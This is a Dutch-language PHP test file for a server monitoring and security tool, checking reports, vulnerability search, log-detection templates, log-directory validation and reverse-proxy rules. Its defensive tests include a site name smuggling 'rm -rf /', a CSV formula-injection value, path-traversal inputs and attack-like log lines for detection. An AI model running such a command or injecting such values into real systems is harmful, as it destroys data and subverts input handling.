// 1.237.0: Once, RateLimit, eigen IP-adressen op één plek
ok(Once::claim('ci_once', 'a', '2026-11') && !Once::claim('ci_once', 'a', '2026-11') && Once::claim('ci_once', 'a', '2026-12')
    && Once::claimFor('ci_once_t', 'x', 3600) && !Once::claimFor('ci_once_t', 'x', 3600), 'Once: één keer per stempel, één keer per tijdvak');
$rlOk = 0;
for ($i = 0; $i < 4; $i++) {
    $rlOk += RateLimit::hit('ci', 'u1', 3, 3600) ? 1 : 0;
}
ok($rlOk === 3 && RateLimit::hit('ci', 'u2', 3, 3600), 'RateLimit: hooguit 3 per uur, per sleutel apart');
ok(is_private_ip('192.168.2.207') && !is_private_ip('8.8.8.8') && Ids::protectedIp('10.1.2.3') && NetScan::isOwnIp('127.0.0.1'), 'Eigen en privé-adressen: één definitie');
// 1.235.0: één verzendroute en één logboek
$nz = Notify::send('CI', 'test', ['channels' => ['pushover' => false, 'email' => false, 'webhook' => false]]);
ok($nz['push'] === null && $nz['email'] === null && $nz['webhook'] === null && Notify::errText(['x']) !== '' && Notify::ip('[::1]') === '::1' && Notify::ip('10.0.0.1:22') === null,
    'Notify: kanalen uit = niets verstuurd; alleen een echt IP-adres');
AgentCommands::audit('ci', 'API-sleutel gemaakt', 'ci-sleutel');
$al = ActionLog::list(['module' => 'admin', 'days' => 1]);
ok(($al[0]['action'] ?? '') === 'API-sleutel gemaakt' && $al[0]['source'] === 'user' && $al[0]['username'] === 'ci', 'Logboek: acties van beheerders (was audit_log) staan in het gewone Logboek');
q('CREATE TABLE IF NOT EXISTS audit_log (id INT AUTO_INCREMENT PRIMARY KEY, username VARCHAR(100), action VARCHAR(50), detail VARCHAR(1000), ip VARCHAR(45), created_at DATETIME)');
q("INSERT INTO audit_log (username, action, detail, ip, created_at) VALUES ('oud', 'Oude actie', 'van vroeger', '10.0.0.9', NOW() - INTERVAL 2 DAY)");
(Closure::bind(static fn() => Installer::auditToActionLog(db()), null, Installer::class))();
ok(!db()->query("SHOW TABLES LIKE 'audit_log'")->fetchColumn() && (int) q("SELECT COUNT(*) FROM host_actions WHERE module = 'admin' AND action = 'Oude actie' AND username = 'oud'")->fetchColumn() === 1,
    'Logboek: het oude actielogboek is bij de update overgezet en de tabel is weg');
save_setting('ci_logboek', 'a');
ChangeLog::settingsDiff(['ci_logboek' => 'a'], ['ci_logboek' => 'b'], 'update', 'CI');
$cfg = array_values(array_filter(ActionLog::list(['module' => 'config', 'days' => 1]), static fn($r) => $r['kind'] === 'change'));
ok($cfg && $cfg[0]['module'] === 'config' && array_key_exists('can_undo', $cfg[0]), 'Logboek: wijzigingen aan instellingen (was het Wijzigingslogboek) staan erin, met terugzetten');
// 1.233.0: ontvangers per rapport
save_setting('mail_to', 'algemeen@voorbeeld.nl');
$rc = Reports::save(['month' => ['to' => 'Directie@Voorbeeld.nl; adviseur@voorbeeld.nl, directie@voorbeeld.nl']])['month'];
ok($rc['to'] === 'directie@voorbeeld.nl, adviseur@voorbeeld.nl' && Reports::recipients($rc) === 'directie@voorbeeld.nl, adviseur@voorbeeld.nl', 'Rapport: eigen ontvangers opgeschoond (kleine letters, zonder dubbele) en alleen die');
$rc = Reports::save(['month' => ['also' => true]])['month'];
ok(Reports::recipients($rc) === 'directie@voorbeeld.nl, adviseur@voorbeeld.nl, algemeen@voorbeeld.nl' && Reports::recipients(Reports::cfg()['vulns']) === null, 'Rapport: ook naar de algemene ontvangers; zonder eigen ontvangers de algemene');
try { Reports::save(['month' => ['to' => 'geen-adres']]); $bad = false; } catch (InvalidArgumentException) { $bad = true; }
ok($bad && Reports::cfg()['month']['to'] === 'directie@voorbeeld.nl, adviseur@voorbeeld.nl', 'Rapport: een ongeldig adres wordt geweigerd, de oude ontvangers blijven');
Reports::log('month', ['ok' => true, 'sent' => ['email']], 'ci');
ok(str_contains((string) q("SELECT detail FROM host_actions WHERE module = 'report' ORDER BY id DESC LIMIT 1")->fetchColumn(), 'adviseur@voorbeeld.nl'), 'Rapport: verzending in het logboek met de ontvangers');
Reports::save(['month' => ['to' => '', 'also' => false]]);
save_setting('mail_to', '');
// 1.234.0: NIS2 als gepland rapport, elk kwartaal
$q = ['on' => true, 'freq' => 'quarter', 'day' => 2, 'time' => '08:00'];
ok(Reports::due('nis2', $q, strtotime('2026-10-02 09:00')) === '2026-Q4' && Reports::due('nis2', $q, strtotime('2026-11-02 09:00')) === null
    && Reports::due('nis2', $q, strtotime('2026-10-01 09:00')) === null && Reports::period('quarter', strtotime('2026-11-10')) === ['2026-07-01', '2026-09-30']
    && Reports::period('quarter', strtotime('2026-02-03')) === ['2025-10-01', '2025-12-31'], 'Rapport elk kwartaal: in jan/apr/jul/okt vanaf de gekozen dag, over het vorige kwartaal');
$nr = Reports::clean('nis2', []);
$nd = Reports::build('nis2');
ok($nr['freq'] === 'quarter' && !in_array('nis2', Reports::clean('all', [])['parts'], true) && str_contains($nd['html'], 'geen juridisch advies') && str_contains($nd['text'], 'A. ')
    && str_contains($nd['short'], 'geregeld'), 'NIS2-rapport: standaard elk kwartaal, niet vanzelf in het maandoverzicht, met maatregelen, disclaimer en samenvatting');
// 1.232.2: links in rapporten en meldingen met de externe URL
$cfgOld = $GLOBALS['sm_config'];
$GLOBALS['sm_config']['base_url'] = 'http://192.168.2.207';
$GLOBALS['sm_config']['external_url'] = 'https://rzsense.voorbeeld.nl/';
$pg = Reports::page('CI', []);
ok(public_url() === 'https://rzsense.voorbeeld.nl' && str_contains($pg, 'href="https://rzsense.voorbeeld.nl/"') && !str_contains($pg, '192.168.2.207'),
    'Externe URL: rapport en meldingen linken naar het externe adres, niet het lokale');
$GLOBALS['sm_config']['external_url'] = '';
ok(public_url() === (Https::adminUrl() ?: 'http://192.168.2.207'), 'Externe URL: zonder externe URL het beheeradres of de basis-URL');
$GLOBALS['sm_config'] = $cfgOld;

section('Kwetsbaarheden doorzoeken (1.248.0)');
save_setting('vuln_enabled', '1');
$vh = [];
foreach (['vs-deb-oud', 'vs-deb-nieuw', 'vs-rocky', 'vs-leeg'] as $nm) {
    q("INSERT INTO hosts (name, address, mode) VALUES (?, '127.0.0.1', 'agent')", [$nm]);
    $vh[$nm] = (int) db()->lastInsertId();
}
$vinv = static fn(int $hid, string $mgr, string $os, array $pk, array $exp = []) => q('INSERT INTO vuln_inventory (host_id, mgr, os_id, os_version, os_name, ecosystem, hash, packages, exposed, restart_svc, updated_at, scanned_at)
    VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, NOW(), NOW())', [$hid, $mgr, 'x', '1', $os, 'Debian:12', substr(md5((string) $hid), 0, 16), json_encode($pk), json_encode($exp), '[]']);
$vinv($vh['vs-deb-oud'], 'dpkg', 'Debian 12', [['libssl3', '3.0.11-1~deb12u2', 'amd64', 'vsssl', '3.0.11-1~deb12u2'], ['openssh-server', '1:9.2p1-2', 'amd64', 'vsssh', '1:9.2p1-2']], [['openssh-server', 22, 'tcp']]);
$vinv($vh['vs-deb-nieuw'], 'dpkg', 'Debian 12', [['libssl3', '3.0.15-1~deb12u1', 'amd64', 'vsssl', '3.0.15-1~deb12u1']]);
$vinv($vh['vs-rocky'], 'rpm', 'Rocky 9', [['vsssl', '1:3.0.7-27.el9', 'x86_64', 'vsssl', '1:3.0.7-27.el9']]);
q("INSERT INTO vuln_cve (cve, severity, cvss, kev) VALUES ('CVE-2099-9001', 4, 9.1, 1), ('CVE-2099-9002', 2, 5.0, 0) ON DUPLICATE KEY UPDATE severity = VALUES(severity)");
$vf = static fn(int $h, string $p, string $v, string $c, ?string $fx) => q('INSERT INTO vuln_findings (host_id, package, version, source, vuln_id, cve, fixed_version, first_seen) VALUES (?, ?, ?, ?, ?, ?, ?, NOW())', [$h, $p, $v, $p, 'T-' . $c, $c, $fx]);
$vf($vh['vs-deb-oud'], 'vsssl', '3.0.11-1~deb12u2', 'CVE-2099-9001', '3.0.15-1~deb12u1');
$vf($vh['vs-deb-oud'], 'vsssl', '3.0.11-1~deb12u2', 'CVE-2099-9002', '3.0.13-1~deb12u1');
$vf($vh['vs-rocky'], 'vsssl', '1:3.0.7-27.el9', 'CVE-2099-9001', '1:3.0.7-29.el9');
$vf($vh['vs-rocky'], 'vsssl', '1:3.0.7-27.el9', 'CVE-2099-9002', null);
q("INSERT INTO vuln_ignore (cve, package, host_id, reason, created_by, created_at) VALUES ('CVE-2099-9002', NULL, ?, 'test', 'test', NOW())", [$vh['vs-rocky']]);
q("INSERT INTO vuln_resolved (host_id, package, version, cve, severity, first_seen, resolved_at) VALUES (?, 'vsssl', '3.0.11-1~deb12u2', 'CVE-2099-9001', 4, NOW(), NOW())", [$vh['vs-deb-nieuw']]);
$r = VulnSearch::search('vsss');
ok(in_array('vsssl', array_column($r['software'], 'name'), true) && in_array('vsssh', array_column($r['software'], 'name'), true), 'zoeken: programma\'s gevonden (ook op een deel van de naam)');
ok(array_column($r['software'], 'open', 'name')['vsssl'] === 2, 'zoeken: open CVE\'s per programma (geaccepteerd telt niet)');
ok(VulnSearch::search('vs-rock')['servers'][0]['name'] === 'vs-rocky' && VulnSearch::search('CVE-2099-900')['cves'] !== [], 'zoeken: servers en CVE\'s');
$w = VulnSearch::where('CVE-2099-9001');
$names = static fn(string $g) => array_column(array_filter($w['groups'][$g], static fn($x) => str_starts_with($x['host'], 'vs-')), 'host');
ok($names('vuln') === ['vs-deb-oud', 'vs-rocky'] || $names('vuln') === ['vs-rocky', 'vs-deb-oud'] || count($names('vuln')) === 2, 'waar: kwetsbaar op beide servers met de oude versie');
ok($names('safe') === ['vs-deb-nieuw'] && $w['groups']['safe'][array_search('vs-deb-nieuw', array_column($w['groups']['safe'], 'host'), true)]['resolved'] !== null, 'waar: niet kwetsbaar (pakket erop, nieuwe versie), met de datum van oplossen');
ok(in_array('vs-leeg', $names('unknown'), true), 'waar: server zonder softwarelijst = onbekend, niet veilig');
$w = VulnSearch::where('CVE-2099-9002');
$names = static fn(string $g) => array_column(array_filter($w['groups'][$g], static fn($x) => str_starts_with($x['host'], 'vs-')), 'host');
ok(in_array('vs-rocky', $names('accepted'), true) && in_array('vs-deb-oud', $names('vuln'), true), 'waar: geaccepteerd apart van kwetsbaar');
$sw = array_column(VulnSearch::software()['programs'], null, 'name');
$deb = array_column($sw['vsssl']['os'], null, 'os')['Debian 12'];
ok($deb['safe'] === '3.0.15-1~deb12u1', 'software: veilig vanaf = de hoogste oplossing van de open CVE\'s (per besturingssysteem)');
ok(array_column($sw['vsssl']['os'], null, 'os')['Rocky 9']['safe'] === '1:3.0.7-29.el9' && !isset($sw['vsssh']), 'software: Rocky apart vergeleken; zonder open CVE niet in de standaardlijst');
ok($sw['vsssl']['kev'] && $sw['vsssl']['sev'][4] === 1, 'software: actief misbruikt en ernst per programma');
$all = array_column(VulnSearch::software(true)['programs'], null, 'name');
ok(isset($all['vsssh']) && count(array_column($all['vsssl']['os'], null, 'os')['Debian 12']['versions']) === 2 && $all['vsssl']['spread'], 'software: alle software, met versies die uiteenlopen');
[$hd, $rows] = VulnSearch::csvFindings();
$csv = VulnSearch::csv($hd, [['=SOM(1)', 'x']]);
ok(str_starts_with($csv, "\xEF\xBB\xBF") && str_contains($csv, ';') && str_contains($csv, "'=SOM(1)"), 'CSV: UTF-8 met BOM, puntkomma\'s en geen formules');
ok(count(array_filter($rows, static fn($r) => str_starts_with($r[0], 'vs-'))) === 3, 'CSV: open kwetsbaarheden zonder de geaccepteerde');
foreach ($vh as $id) {
    q('DELETE FROM hosts WHERE id = ?', [$id]);
}

section('Bibliotheek met vaste zoekacties (1.250.0)');
$lib = array_column(LogLibrary::templates(), null, 'key');
$bad = [];
foreach ($lib as $k => $tp) {
    if (LogStore::parseQuery($tp['q'])['error'] || is_string(LogWatch::clean($tp))) {
        $bad[] = $k;
    }
}
ok(count($lib) >= 20 && !$bad, 'bibliotheek: alle sjablonen zijn geldige zoekacties' . ($bad ? ' (fout: ' . implode(', ', $bad) . ')' : ''));
// Elk sjabloon herkent een echte logregel, en niet een gewone
$samples = [
    'ssh_bruteforce' => ['Nov 12 10:00:01 web1 sshd[123]: Failed password for root from 1.2.3.4 port 22 ssh2', 'sshd[1]: Accepted publickey for bob'],
    'ssh_root' => ['sshd[9]: Accepted password for root from 10.0.0.5 port 50000 ssh2', 'sshd[9]: Accepted publickey for bob from 10.0.0.5 port 1 ssh2'],
    'ssh_invalid' => ['sshd[1]: Invalid user admin from 5.6.7.8 port 4444', 'sshd[1]: Connection closed by 1.2.3.4'],
    'sudo_wrong' => ['sudo:   bob : 3 incorrect password attempts ; TTY=pts/0', 'sudo: bob : TTY=pts/0 ; COMMAND=/bin/ls'],
    'user_new' => ['useradd[812]: new user: name=evil, UID=1001, GID=1001', 'usermod[1]: change user bob shell'],
    'user_sudo' => ["usermod[900]: add 'evil' to group 'sudo'", "usermod[900]: add 'bob' to group 'docker'"],
    'oom' => ['kernel: Out of memory: Killed process 1234 (mysqld) total-vm:1000kB', 'kernel: eth0: link up'],
    'disk_io' => ['kernel: blk_update_request: I/O error, dev sda, sector 123', 'kernel: sda: sda1 sda2'],
    'fs_ro' => ['kernel: EXT4-fs (sda1): Remounting filesystem read-only', 'kernel: EXT4-fs (sda1): mounted filesystem'],
    'panic' => ['kernel: INFO: task jbd2/sda1-8:300 blocked for more than 120 seconds.', 'kernel: Booting Linux'],
    'svc_crash' => ['systemd[1]: nginx.service: Failed with result \'exit-code\'.', 'systemd[1]: Started nginx.service.'],
    'segfault' => ['kernel: php-fpm[2211]: segfault at 0 ip 0000 sp 0000 error 4', 'kernel: php-fpm started'],
    'web_5xx' => ['1.2.3.4 - - [12/Nov/2026:10:00:00 +0100] "GET / HTTP/1.1" 502 157 "-" "curl"', '1.2.3.4 - - [12/Nov/2026:10:00:00 +0100] "GET /500 HTTP/1.1" 200 15 "-" "curl"'],
    'web_upstream' => ['[error] 31#31: *1 upstream timed out (110: Connection timed out) while reading', '[notice] 1#1: signal process started'],
    'web_scan' => ['1.2.3.4 - - [12/Nov/2026] "GET /.env HTTP/1.1" 404 0', '1.2.3.4 - - [12/Nov/2026] "GET /index.html HTTP/1.1" 200 10'],
    'db_crash' => ['mysqld got signal 11 ;', 'mysqld: ready for connections.'],
    'db_aborted' => ['[Warning] Aborted connection 123 to db: \'app\' user: \'app\'', '[Note] Server socket created'],
    'pg_fatal' => ['FATAL:  password authentication failed for user "x"', 'LOG:  database system is ready'],
    'mail_deferred' => ['postfix/smtp[1]: 4A2: to=<a@b.nl>, status=deferred (connection timed out)', 'postfix/smtp[1]: 4A2: to=<a@b.nl>, status=sent'],
    'mail_auth' => ['postfix/smtpd[1]: warning: unknown[1.2.3.4]: SASL LOGIN authentication failed: UGFzc3dvcmQ6', 'postfix/smtpd[1]: connect from unknown'],
    'f2b_bans' => ['fail2ban.actions [999]: NOTICE  [sshd] Ban 1.2.3.4', 'fail2ban.actions [999]: NOTICE  [sshd] Unban 1.2.3.4'],
];
$wrong = [];
foreach ($samples as $k => [$hit, $miss]) {
    $p = LogStore::parseQuery($lib[$k]['q']);
    if (!LogStore::lineMatch($hit, $p) || LogStore::lineMatch($miss, $p)) {
        $wrong[] = $k;
    }
}
ok(!$wrong, 'bibliotheek: elk sjabloon herkent een echte logregel en slaat een gewone over' . ($wrong ? ' (fout: ' . implode(', ', $wrong) . ')' : ''));
// 1.253.0: Axigen (regels zoals in /var/opt/axigen/log/everything.txt)
$ax = [
    'ax_auth' => ['2026-11-13 10:00:01 +0100 08 rl01 IMAP:0001A2B3: Authentication failed for user [jan@voorbeeld.nl]', '2026-11-13 10:00:01 +0100 08 rl01 IMAP:0001A2B3: User jan@voorbeeld.nl logged in'],
    'ax_relay' => ['2026-11-13 10:00:01 +0100 08 rl01 SMTP-IN:00A1: Relaying denied for <x@elders.com> from 1.2.3.4', '2026-11-13 10:00:01 +0100 08 rl01 SMTP-IN:00A1: Connection accepted from 1.2.3.4'],
    'ax_deferred' => ['2026-11-13 10:00:01 +0100 08 rl01 SMTP-OUT:00B2: Message deferred, will retry: 451 4.7.1 Try again later', '2026-11-13 10:00:01 +0100 08 rl01 SMTP-OUT:00B2: Message delivered to mx.elders.com: 250 2.0.0 OK'],
    'ax_blocklisted' => ['2026-11-13 10:00:01 +0100 08 rl01 SMTP-OUT:00B3: 554 5.7.1 Service unavailable; Client host [1.2.3.4] blocked using zen.spamhaus.org', '2026-11-13 10:00:01 +0100 08 rl01 SMTP-OUT:00B3: Connected to mx.elders.com'],
    'ax_bounce' => ['2026-11-13 10:00:01 +0100 08 rl01 SMTP-OUT:00B4: Delivery failed: 550 5.1.1 User unknown', '2026-11-13 10:00:01 +0100 08 rl01 SMTP-OUT:00B4: Message delivered: 250 2.0.0 OK'],
    'ax_virus' => ['2026-11-13 10:00:01 +0100 08 rl01 PROCESSING:00C1: Virus found: Eicar-Test-Signature, message discarded', '2026-11-13 10:00:01 +0100 08 rl01 PROCESSING:00C1: Message scanned, clean'],
    'ax_restart' => ['2026-11-13 10:00:01 +0100 02 rl01 SERVER:00000001: Axigen is shutting down', '2026-11-13 10:00:01 +0100 08 rl01 SMTP-IN:00A1: Connection closed'],
    'ax_license' => ['2026-11-13 10:00:01 +0100 02 rl01 SERVER:00000001: License expires in 7 days', '2026-11-13 10:00:01 +0100 08 rl01 SERVER:00000001: License check OK for 25 users'],
    'ax_disk' => ['2026-11-13 10:00:01 +0100 02 rl01 STORAGE:0001: Error writing message: No space left on device', '2026-11-13 10:00:01 +0100 08 rl01 STORAGE:0001: Message stored'],
];
$wrong = [];
foreach ($ax as $k => [$hit, $miss]) {
    $p = LogStore::parseQuery($lib[$k]['q']);
    if ($p['error'] || !LogStore::lineMatch($hit, $p) || LogStore::lineMatch($miss, $p) || $p['sources'] !== ['axigen']) {
        $wrong[] = $k;
    }
}
ok(isset($lib['ax_silent']) && $lib['ax_silent']['mode'] === 'none' && !$wrong, 'bibliotheek Axigen: elk sjabloon herkent een Axigen-regel, slaat een gewone over en zoekt alleen in de Axigen-bron' . ($wrong ? ' (fout: ' . implode(', ', $wrong) . ')' : ''));
// bron: past ook op het pad en de soort van een bron
q("INSERT INTO hosts (name, address, mode) VALUES ('ll-host', '127.0.0.1', 'agent')");
$llh = (int) db()->lastInsertId();
q("INSERT INTO log_sources (host_id, name, kind, spec, level, enabled, created_at) VALUES (?, 'Webserver', 'file', '/var/log/nginx/*.log', 0, 1, NOW()), (?, 'Systeem', 'journal', '', 0, 1, NOW())", [$llh, $llh]);
[, $srcIds] = LogStore::scope(LogStore::parseQuery('x bron:nginx'), [], []);
[, $jIds] = LogStore::scope(LogStore::parseQuery('x bron:journal'), [], []);
ok(count($srcIds) >= 1 && count($jIds) >= 1, 'bron: zoekt ook in het pad (nginx) en de soort (journal), niet alleen in de naam');
$lst = array_column(LogLibrary::list()['templates'], null, 'key');
ok($lst['web_5xx']['fits'] && !$lst['web_5xx']['via_journal'] && $lst['ssh_bruteforce']['via_journal'], 'bibliotheek: past bij nginx via het pad; SSH alleen via de journal');
q('DELETE FROM log_watches');
LogWatch::reset();
$r = LogLibrary::add([['key' => 'web_5xx', 'threshold' => 80, 'severity' => 2], ['key' => 'backup_none', 'q' => '"rsync done"'], ['key' => 'onbekend']], 'test');
$w = q("SELECT * FROM log_watches ORDER BY id")->fetchAll();
ok(count($r['added']) === 2 && (int) $w[0]['threshold'] === 80 && (int) $w[0]['severity'] === 2 && $w[1]['q'] === '"rsync done"' && $w[1]['mode'] === 'none' && (int) $w[0]['per_host'] === 1,
    'bibliotheek: toevoegen met eigen drempel, ernst en zoektekst; per server; onbekend sjabloon overgeslagen');
$r = LogLibrary::add([['key' => 'web_5xx']], 'test');
ok(!$r['added'] && $r['skipped'][0]['why'] !== '', 'bibliotheek: hetzelfde sjabloon niet twee keer');
$lst = array_column(LogLibrary::list()['templates'], null, 'key');
ok($lst['web_5xx']['added'] && $lst['backup_none']['added'], 'bibliotheek: toegevoegd gemarkeerd (ook met een eigen zoektekst)');
q('DELETE FROM log_watches');
q('DELETE FROM hosts WHERE id = ?', [$llh]);

section('Logmappen per server (1.251.0)');
ok(LogStore::cleanDirs('/opt/app/logs/ /srv/x,/opt/app/logs relatief /a/../etc /home/.ssh /') === ['/opt/app/logs', '/srv/x'],
    'logmappen: alleen volledige paden, zonder .., verborgen mappen of de hele schijf; dubbele weg');
ok(LogStore::badDirs('/opt/ok ../x /a/.ssh') === ['../x', '/a/.ssh'], 'logmappen: ongeldige paden worden gemeld');
q("INSERT INTO hosts (name, address, mode) VALUES ('ld-host', '127.0.0.1', 'agent')");
$ldh = (int) db()->lastInsertId();
$before = (int) q('SELECT logscan_req FROM hosts WHERE id = ?', [$ldh])->fetchColumn();
ok(is_string(LogStore::saveDirs($ldh, '/opt/a /etc/../x')), 'logmappen: opslaan weigert een ongeldig pad');
ok(LogStore::saveDirs($ldh, '/opt/app/logs /srv/web') === ['/opt/app/logs', '/srv/web'] && (int) q('SELECT logscan_req FROM hosts WHERE id = ?', [$ldh])->fetchColumn() === $before + 1,
    'logmappen: opslaan en meteen opnieuw laten zoeken');
ok(LogStore::browseAsk($ldh, '/opt/app') === null && is_string(LogStore::browseAsk($ldh, 'opt')), 'bladeren: alleen een volledig pad');
$lines = implode("\n", LogStore::agentLines($ldh));
ok(str_contains($lines, "0\tlogdirs\t/opt/app/logs /srv/web") && str_contains($lines, "0\tlogbrowse\t1\t/opt/app") && str_contains($lines, "0\tlogscan\t"),
    'logmappen: de agent krijgt de mappen, de vraag om te bladeren en opnieuw zoeken (ook zonder bronnen)');
ok(LogStore::browse($ldh)['pending'] === true, 'bladeren: wacht op de agent');
LogStore::storeBrowse($ldh, ['req' => 1, 'path' => '/opt/app', 'real' => '/opt/app', 'err' => '', 'dirs' => [['logs', 2, 1], ['../x', 0, 1]], 'files' => [['app.log', 10, 1700000000, 1]]]);
$b = LogStore::browse($ldh);
ok($b['pending'] === false && $b['result']['dirs'][0] === ['logs', 2, 1] && $b['result']['dirs'][1][0] === '..x' && $b['result']['files'][0][3] === 1,
    'bladeren: het antwoord van de agent komt terug (namen zonder /)');
LogStore::storeScan($ldh, ['at' => time(), 'req' => 1, 'dirs' => '/var/log /opt/app/logs', 'files' => [['/opt/app/logs/app.log', 10, time()]], 'local' => '/var/log',
    'max' => '/var/log /opt /srv', 'refused' => [['/srv/web', 'bestaat niet']], 'ok' => '/opt/app/logs']);
$f = LogStore::found($ldh);
$st = array_column($f['extra'], 'state', 'dir');
ok($f['supported'] && $f['local'] === '/var/log' && $f['max'] === '/var/log /opt /srv' && $st === ['/opt/app/logs' => 'ok', '/srv/web' => 'refused'] && $f['extra'][1]['why'] === 'bestaat niet',
    'logmappen: actief en geweigerd (met reden) volgens de agent');
LogStore::saveDirs($ldh, '/opt/app/logs /srv/web /data/new');
$st = array_column(LogStore::found($ldh)['extra'], 'state', 'dir');
ok($st['/data/new'] === 'wait', 'logmappen: een nieuwe map wacht op de agent');
LogStore::storeScan($ldh, ['at' => time(), 'req' => 2, 'dirs' => '/var/log', 'files' => []]);
ok(LogStore::found($ldh)['supported'] === false, 'logmappen: een oude agent (zonder local) wordt herkend');
q('DELETE FROM hosts WHERE id = ?', [$ldh]);

section('Voortgang van lange taken (1.252.0)');
ok(Job::start('portscan:1', 'admin', 2) && !Job::start('portscan:1', 'admin', 2), 'taak: begint, en niet twee keer tegelijk');
Job::step('portscan:1', 1, 'ports', 100);
Job::tick('portscan:1', 40, '3 open');
$j = Job::get('portscan:1');
ok($j['running'] && $j['step'] === 1 && $j['stage'] === 'ports' && $j['done'] === 40 && $j['total'] === 100 && $j['label'] === '3 open' && $j['who'] === 'admin', 'taak: stap, teller en label');
ok(!Job::stopped('portscan:1') && Job::requestStop('portscan:1') && Job::stopped('portscan:1'), 'taak: stoppen vragen');
Job::finish('portscan:1', 'stopped', 'gestopt');
$j = Job::get('portscan:1');
ok(!$j['running'] && $j['state'] === 'stopped' && !Job::requestStop('portscan:1') && Job::start('portscan:1', 'x', 1), 'taak: gestopt, daarna kan een nieuwe beginnen');
q("UPDATE jobs SET updated_at = NOW() - INTERVAL 5 MINUTE WHERE k = 'portscan:1'");
$j = Job::get('portscan:1');
ok($j['stale'] && $j['state'] === 'error' && !$j['running'] && Job::start('portscan:1', 'x', 1), 'taak: vastgelopen (geen teken van leven) telt als mislukt; opnieuw beginnen mag');
q("DELETE FROM jobs");
$calls = 0;
$open = PortScan::scan('127.0.0.1', range(40000, 40599), 0.3, 200, static function (int $done, int $total) use (&$calls): bool {
    $calls++;
    return $done < 200;   // na het eerste groepje stoppen
});
ok($calls === 1 && is_array($open), 'poortscan: voortgang na elk groepje, en stoppen houdt meteen op');
$oldNets = (string) setting('trusted_networks', '');
save_setting('trusted_networks', '192.168.77.0/24');
Job::start('netscan', 'admin', 2);
Job::requestStop('netscan');
NetScan::$job = 'netscan';
$stoppedOk = false;
try {
    NetScan::sweep();
} catch (JobStopped $e) {
    $stoppedOk = str_contains($e->getMessage(), '0 van 254');
}
NetScan::$job = null;
$j = Job::get('netscan');
ok($stoppedOk && $j['stage'] === 'ping' && $j['total'] === 254, 'netwerkscan: stoppen werkt al tijdens het pingen (stap 1, 254 adressen)');
q("DELETE FROM jobs");
save_setting('trusted_networks', $oldNets);

section('Reverse proxy beschermen (1.254.0)');
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('px-host', '127.0.0.1', 'agent', '1.97.0')");
$pxh = (int) db()->lastInsertId();
$pxHost = q('SELECT * FROM hosts WHERE id = ?', [$pxh])->fetch();
ok(ProxyGuard::agentLines($pxh) === [], 'proxy: zonder de rol krijgt de agent niets');
ProxyGuard::fromAgent($pxHost, ['proxy' => ['kind' => 'swag', 'engine' => 'podman', 'ctr' => 'swag', 'hook' => 0, 'state' => 'off', 'sites' => [
    ['name' => 'vaultwarden.*', 'names' => ['vaultwarden.*'], 'up' => 'vaultwarden:80', 'file' => 'vaultwarden.subdomain.conf'],
    ['name' => 'portainer.*', 'names' => ['portainer.*'], 'up' => 'portainer:9000', 'file' => 'portainer.subdomain.conf'],
    ['name' => 'blog.example.nl', 'names' => ['blog.example.nl', 'www.example.nl'], 'up' => 'ghost:2368', 'file' => 'blog.subdomain.conf'],
    ['name' => 'kapot; rm -rf /', 'names' => [], 'up' => '', 'file' => '']]]]);
$sites = array_column(ProxyGuard::sites($pxh), null, 'site');
ok(count($sites) === 3 && $sites['vaultwarden.*']['lan_mode'] === 'paths' && $sites['vaultwarden.*']['lan_paths'] === '/admin'
    && $sites['portainer.*']['lan_mode'] === 'site' && $sites['blog.example.nl']['lan_mode'] === 'off' && $sites['blog.example.nl']['rate'] === 'normal',
    'proxy: sites van de agent (ongeldige naam overgeslagen), standaard per app: Vaultwarden /admin, Portainer hele site, blog open');
ok(ProxyGuard::setRole($pxh, true, 'test') === null, 'proxy: rol aan');
save_setting('proxy_on', '0');
ok(ProxyGuard::agentLines($pxh) === ["0\tproxy\toff"], 'proxy: hoofdschakelaar uit = de agent haalt alles weg');
save_setting('proxy_on', '1');
$oldNets = (string) setting('trusted_networks', '');
save_setting('trusted_networks', '192.168.1.0/24');
save_setting('proxy_lan_extra', '10.8.0.0/24');
$lines = ProxyGuard::agentLines($pxh);
ok($lines[0] === "0\tproxy\ton" && str_starts_with($lines[1], "0\tproxylan\t192.168.1.0/24 10.8.0.0/24") && in_array("0\tproxysite\tvaultwarden.*\tpaths\t/admin\tnormal\t1", $lines, true)
    && in_array("0\tproxysite\tportainer.*\tsite\t-\tnormal\t1", $lines, true), 'proxy: regels voor de agent (aan, mijn netwerk, beleid per site)');
// 1.263.0: een eigen agent-server op internet mag langs "alleen vanaf het LAN" (anders 403 bij rapporteren en bijwerken)
q("UPDATE hosts SET agent_ip = '198.51.100.88' WHERE id = ?", [$pxh]);
Ids::agentIps(true);
$pxl = explode(' ', explode("\t", ProxyGuard::agentLines($pxh)[1])[2]);
ok(array_slice($pxl, 0, 2) === ['192.168.1.0/24', '10.8.0.0/24'] && in_array('198.51.100.88', $pxl, true), 'proxy: eigen agent-server (publiek IP) telt als eigen netwerk');
save_setting('trusted_networks', ''); save_setting('proxy_lan_extra', '');
$pxl = ProxyGuard::lanNets();
ok(array_slice($pxl, 0, count(PRIVATE_NETWORKS)) === PRIVATE_NETWORKS && in_array('198.51.100.88', $pxl, true), 'proxy: niets ingesteld = privé-netwerken, plus de agent-servers');
save_setting('trusted_networks', '192.168.1.0/24'); save_setting('proxy_lan_extra', '10.8.0.0/24');
q('UPDATE hosts SET agent_ip = NULL WHERE id = ?', [$pxh]);
Ids::agentIps(true);
$lines = ProxyGuard::agentLines($pxh);
ok(is_string(ProxyGuard::saveSite($pxh, ['site' => 'blog.example.nl', 'lan_mode' => 'paths', 'lan_paths' => '/../etc', 'rate' => 'normal'], 'test'))
    && is_string(ProxyGuard::saveSite($pxh, ['site' => 'blog.example.nl', 'lan_mode' => 'paths', 'lan_paths' => '', 'rate' => 'normal'], 'test'))
    && is_string(ProxyGuard::saveSite($pxh, ['site' => 'blog.example.nl', 'lan_mode' => 'alles', 'rate' => 'normal'], 'test')),
    'proxy: ongeldig pad, leeg pad bij adminpaden en een onbekende keuze worden geweigerd');
ok(ProxyGuard::saveSite($pxh, ['site' => 'blog.example.nl', 'enabled' => 1, 'lan_mode' => 'paths', 'lan_paths' => '/ghost, /ghost/api/admin', 'rate' => 'strict', 'bots' => 0], 'test') === null
    && ProxyGuard::saveSite($pxh, ['site' => 'portainer.*', 'enabled' => 0, 'lan_mode' => 'site', 'rate' => 'off', 'bots' => 1], 'test') === null, 'proxy: beleid per site opslaan');
$lines = ProxyGuard::agentLines($pxh);
